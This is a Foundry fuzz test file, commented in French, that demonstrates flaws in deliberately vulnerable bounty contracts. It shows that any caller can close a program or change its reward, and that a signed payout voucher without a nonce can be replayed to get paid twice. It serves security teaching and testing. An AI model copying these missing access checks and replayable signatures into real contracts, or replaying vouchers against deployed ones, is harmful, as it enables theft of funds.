// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyRegistry} from "../../src/vulnerable/BountyRegistry.sol";
import {BountyVoucherPayout} from "../../src/vulnerable/BountyVoucherPayout.sol";

contract FuzzVulnerableTest is Test {
    BountyRegistry reg;
    BountyVoucherPayout voucher;

    uint256 companyKey = 0xA11CE; // cle de TEST sans valeur
    address company;
    address alice = makeAddr("alice");

    function setUp() public {
        company = vm.addr(companyKey);
        vm.deal(company, 100 ether);

        reg = new BountyRegistry();
        voucher = new BountyVoucherPayout(company);

        vm.startPrank(company);
        reg.createProgram{value: 5 ether}();
        voucher.fund{value: 5 ether}();
        vm.stopPrank();
    }

    // FAILLE PROUVEE : n'importe quelle adresse peut fermer le programme
    function testFuzz_anyoneCanCloseProgram(address caller) public {
        vm.assume(caller != company);

        vm.prank(caller);
        reg.closeProgram(1); // ne revert pas

        (,, bool active) = reg.programs(1);
        assertFalse(active);
    }

    // FAILLE PROUVEE : n'importe qui peut modifier la recompense
    function testFuzz_anyoneCanSetReward(address caller, uint256 newReward) public {
        vm.assume(caller != company);

        vm.prank(caller);
        reg.setReward(1, newReward); // ne revert pas

        (, uint256 reward,) = reg.programs(1);
        assertEq(reward, newReward);
    }

    // FAILLE PROUVEE : une seule signature est rejouable (pas de nonce)
    function testFuzz_voucherCanBeReplayed(uint256 amount) public {
        amount = bound(amount, 1, 2 ether);

        bytes32 digest = voucher.voucherDigest(alice, amount);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(companyKey, digest);

        voucher.claim(alice, amount, v, r, s);
        voucher.claim(alice, amount, v, r, s); // le rejeu reussit

        assertEq(alice.balance, 2 * amount); // paye deux fois pour une signature
    }
}

